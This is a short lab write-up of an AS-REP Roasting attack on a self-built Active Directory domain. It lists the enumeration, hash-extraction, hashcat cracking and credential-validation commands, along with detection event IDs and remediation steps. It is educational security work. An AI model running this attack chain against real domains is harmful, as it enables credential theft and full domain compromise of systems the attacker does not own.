# AS-REP Roasting — Active Directory Lab

## Overview

A full AS-REP Roasting attack chain executed in a self-built Active Directory lab.

**Environment:**
- Domain: `test.local`
- DC IP: `192.168.1.40`
- 1 Domain Controller + 3 Windows 10 workstations
- Attacker: Kali Linux

**MITRE ATT&CK:** `T1558.004`

## Attack Chain

| Phase | Command | Result |
|-------|---------|--------|
| Enumeration | `Get-DomainUser -PreauthNotRequired` | Found `user1` (Admin) and `user2` |
| Extraction | `Get-ASREPHash -UserName user2 -Domain test.local -Server 192.168.1.40` | Obtained AS-REP hash |
| Cracking | `hashcat -m 18200 -a 0 hashes.asreproast rockyou.txt` | Recovered `Password2` in <1s |
| Validation | `netexec smb 192.168.1.40 -u user2 -p 'Password2' --shares` | Confirmed valid credentials |

**Critical finding:** `user1` is a member of `Administrators` and also has `DONT_REQ_PREAUTH` enabled. Cracking its hash means full domain compromise.

## Detection Signals

| Event ID | Signal | Meaning |
|----------|--------|---------|
| 4768 | `PreAuthType = 0` | TGT requested without preauthentication |
| 4769 | Encryption type `0x17` | RC4 ticket — weak crypto |
| 4625 | Correlated with 4768 | Failed logon during AS-REQ |

## Remediation

- Audit accounts with `DONT_REQ_PREAUTH` enabled
- Re-enable Kerberos preauthentication
- Use gMSA for service accounts
- Monitor Event ID 4768 with `PreAuthType = 0`

## Troubleshooting Notes

| Issue | Root Cause | Fix |
|-------|-----------|-----|
| `0x80005000` LDAP error | Logged in as a user not present in AD | Switched to valid domain account |
| `Invalid IP address` | Script received two DC IPs | Passed `-Server` explicitly |
| `ModuleNotFoundError: h11` | Missing dependency in netexec | Installed via pip / used impacket |

## Disclaimer

Executed in a private, self-owned lab for educational purposes only.
